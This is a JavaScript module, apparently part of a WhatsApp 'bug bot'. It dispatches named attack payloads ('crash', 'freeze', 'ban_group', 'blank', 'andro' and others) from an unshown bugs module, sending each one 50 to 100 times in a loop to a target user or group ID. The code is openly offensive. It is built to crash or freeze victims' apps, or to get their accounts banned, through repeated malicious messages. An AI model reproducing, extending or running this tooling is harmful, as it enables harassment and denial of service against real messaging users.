const bugs = require('./bugs');
const { sleep } = require('../utils/helper');
const logger = require('../utils/logger');

async function sendBugPayload(sock, bug, targetJid) {
  switch (bug) {
    case "crsh":
      for (let i = 0; i < 50; i++) {
        await bugs.crlNezFlow(sock, targetJid);
        await sleep(100);
      }
    break;
    case "invis":
      for (let i = 0; i < 100; i++) {
        await bugs.hu2n7sh(sock, targetJid);
        await sleep(100);
      }
      break;
    case "ban_group":
      for (let i = 0; i < 100; i++) {
        await bugs.banngb1(sock, targetJid);
        await sleep(100);
       }
      break;
    case "bannido":
      for (let i = 0; i < 100; i++) {
        await bugs.groupBanss(sock, targetJid);
        await sleep(100);
      }
      break;
    case "freeze":
      for (let i = 0; i < 100; i++) {
        await bugs.rorrr(sock, targetJid);
        await sleep(100);
      }
      break;
    case "delay":
      for (let i = 0; i < 100; i++) {
        await bugs.imagedelay(sock, targetJid);
        await sleep(100);
      }
      break;
    case "crash":
      for (let i = 0; i < 100; i++) {
        await bugs.ForceVideo(sock, targetJid);
        await sleep(100);
      }
      break;
    case "blank":
      for (let i = 0; i < 100; i++) {
        await bugs.CosmicTr4sh(sock, targetJid);
        await sleep(100);
      }
      break;
   case "andro":
      for (let i = 0; i < 100; i++) {
        await bugs.SelatanArea(targetJid);
        await sleep(100);
      }
      break;

    default:
      logger.warn('PAYLOAD', `Unknown payload requested: '${bug}'`);
      break;
  }
}

module.exports = {
  sendBugPayload,
  ...bugs
};
